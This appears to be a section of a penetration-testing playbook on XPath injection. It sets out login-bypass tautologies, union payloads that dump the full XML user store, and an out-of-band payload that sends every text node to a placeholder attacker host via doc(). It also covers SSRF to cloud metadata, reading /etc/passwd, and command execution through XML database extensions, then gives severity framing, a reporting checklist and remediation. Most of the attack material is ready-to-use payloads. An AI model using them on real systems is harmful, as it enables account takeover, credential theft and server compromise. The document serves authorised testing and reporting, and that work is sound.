# Authentication Bypass, Impact & Reporting

Turning a confirmed injection into report-grade impact: login bypass with correct
operator precedence, full XML-tree exfiltration, SSRF/file-read/RCE escalation, and the
checklist triage accepts. Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha ·
`★` high-signal.

---

## 1. Authentication bypass (precedence done right)

The target query ANDs username and password in one predicate:
```
//users/user[username/text()='‹U›' and password/text()='‹P›']
```
Login "succeeds" when this selects ≥1 node. Because `and` binds tighter than `or`, a
naïve `' or '1'='1` in the username becomes:
```
[username='' or ('1'='1' and password='‹P›')]
```
— still needs the password unless your `or` short-circuits the whole thing. It *does*
select all users here (because `'1'='1'` is true and ORs in), but to be robust across
templates use a form whose OR dominates the entire predicate.

**▸ AB1. Username-field universal bypass ★.** Make the leading OR true and absorb the
trailing clause with a second OR.
```
Username:  ' or '1'='1' or 'a'='a
Password:  anything
→ [username='' or '1'='1' or 'a'='a' and password='anything']   ← true, selects users
```

**▸ AB2. Log in as a specific user ★.** Match the chosen account, OR away the password.
```
Username:  admin' or 'a'='a
Password:  x' or 'a'='a
→ [username='admin' or 'a'='a' and password='x' or 'a'='a']
```
⚑ Verify which node the app authenticates as — if it logs in as the *first* selected
node, constrain your injection to select only the target (`username='admin' and ...`) so
you don't land on the wrong account.

**▸ AB3. Empty-credential tautology.**
```
Username:  ' or ''='
Password:  ' or ''='
```

**▸ AB4. Numeric/attribute login context.**
```
' or 1=1 or ''='            (string)        or 1=1            (numeric id login)
```

**▸ AB5. Double-quoted template.**
```
" or "1"="1" or "a"="a
```

**▸ AB6. First-user select (when "admin is user 1").**
```
Username:  ' or position()=1 or 'a'='a
```

⚑ Behaviour hinges on **how the app reacts to a multi-node result**: some grant the first
node's session (great — you're in), some error on >1 node ("ambiguous"), some only check
"count>0" (any tautology logs you in, possibly as nobody/guest). Probe with AB1 and read
*who* you become.

---

## 2. Full XML-tree exfiltration (the headline impact)

An XML user store read start-to-finish is the equivalent of dumping a credentials table.

**▸ In-band union dump ★.** If a node set renders, union the whole document in:
```
']|//*|a['                           (every element)
']|//user/*|a['                      (every field of every user)
']|//@*|a['                          (every attribute)
']|//text()|a['                      (every text node)
```
Then read usernames/passwords/roles/tokens straight from the response. Collapse a record
into one cell with `concat()` (`03` §F4).

**▸ Blind dump.** No reflection → drive the char-by-char walk (`04`) across every node
discovered via `count()`/`name()` (`03` §D). Prove the capability by extracting one full
credential pair.

**▸ OOB dump (2.0+) ★.** Fastest — ship the serialized tree to your host
(`05` §3):
```
']|doc(concat('http://‹YOUR-HOST›/?d=',encode-for-uri(string-join(//text(),'|'))))|a['
```

State in the report: *the injection grants read access to the entire backing XML
document, including all usernames and password values.*

---

## 3. Information disclosure beyond credentials

The query can reach any node in the document the engine loads: session tokens, API keys,
PII, internal config, role/ACL data, pricing, hidden catalogue entries. Union them in or
walk them blind. Even without auth, leaking the document structure (`name()`/`count()`,
`03` §D) is a reportable info-disclosure and the map for deeper extraction.

---

## 4. Authorization / logic bypass

Where XPath resolves an entitlement boolean (`boolean(/acl/user[@name='‹U›']/perm='admin')`),
injecting a tautology flips the decision:
```
‹U› = x' or 'a'='a        →   boolean(/acl/user[@name='x' or 'a'='a']/perm='admin')  → true
```
Impact: privilege escalation / access-control bypass — chain with the `../access-control`
skill for the broader authz story.

---

## 5. SSRF → file read → RCE (XPath 2.0+/XQuery)

Only on a 2.0+/XQuery engine (`01` §3, `05`). The escalation ladder:

- **SSRF** — `doc()`/`doc-available()` to internal hosts and cloud metadata (`05` §2).
  Impact: internal network reach, metadata credential theft.
- **Local file read** — `unparsed-text('file:///etc/passwd')` / `doc()` for XML
  (`05` §4). Impact: source, secrets, config disclosure.
- **RCE** — native XML DB extension modules: BaseX `proc:system`, eXist-db
  `process:execute`/`util:eval`, MarkLogic `xdmp:eval`/`xdmp:spawn` (`05` §6). Impact:
  full server compromise.

Demonstrate each with the least-invasive proof (callout to your host, one file's first
line, `id`/version), and report the ceiling.

---

## 6. Impact ladder (what to aim for)

```
'  parse error (injection proven)
 → widen result set / AUTHENTICATION BYPASS
 → union-read the backing document (credentials, tokens, PII)
 → blind/OOB exfiltration of the full XML tree
 → authorization/entitlement bypass (privesc)
 → [XPath 2.0+/XQuery] SSRF (internal + cloud metadata)
 → [XPath 2.0+/XQuery] local file read (unparsed-text / doc / file: module)
 → [native XML DB] REMOTE CODE EXECUTION (proc:system / util:eval / xdmp:*)
```
Always report the **highest demonstrated** rung with a minimal reproducible PoC.

---

## 7. Severity framing

- **Auth bypass / full credential-store read** → Critical/High. It's unauthenticated
  access + mass credential disclosure.
- **Blind read of sensitive XML (PII/tokens)** → High.
- **SSRF to cloud metadata with credential theft** → Critical.
- **File read / RCE via XQuery engine** → Critical.
- **Structure/info disclosure only** → Medium, but note it enables the above.

---

## 8. Reporting checklist (what makes triage accept it)

- **Channel/type** (in-band / boolean-blind / time-blind / OOB / error-based) and
  **engine** (XPath 1.0 vs 2.0+/XQuery, library/product if known).
- **Exact injection point** — parameter/field/header + the full request.
- **Context + breakout** used (string/numeric/node/function; the balanced payload) and
  any **filter/WAF bypass** applied.
- **Minimal PoC** — the request and the raw response showing the widened set, the leaked
  node, the OOB callback hit, or the auth-bypassed session. For blind, the oracle request
  pair (TRUE vs FALSE) + one extracted secret.
- **Highest demonstrated impact** — auth bypass, the extracted credential pair, the SSRF
  callback, the file's first line, or `id` output — with a **safe/scoped** PoC on your own
  accounts and collaborator host.
- **Affected data/scope** — what the query can reach (whole store? one document?).
- **Remediation:**
  - **Parameterized / precompiled XPath** — bind user input as variables, never
    concatenate. (`XPathExpression` + `XPathVariableResolver` in Java; `DOMXPath` with
    bound params / `XQueryService` prepared expressions; `.NET XPathExpression` +
    `XsltArgumentList`/variables.)
  - **Strict input validation / allow-listing** (type, length, charset) on anything that
    reaches a query.
  - **Escape XPath metacharacters** (`' " [ ] / ( ) : @ *` and quotes) if binding is truly
    impossible — second-best.
  - **Disable `doc()`/`collection()`/`unparsed-text()`/external access** and extension
    modules on 2.0+/XQuery engines; run the XML DB with least privilege, no shell module.
  - **Suppress verbose XPath/XQuery errors** to the client.
  - Prefer a proper datastore over XML-as-database for auth.

> Keep every demonstration on your own test accounts and your own infrastructure.
> Extract only enough to prove the finding; never run destructive XQuery Update or
> command-execution payloads against live systems.
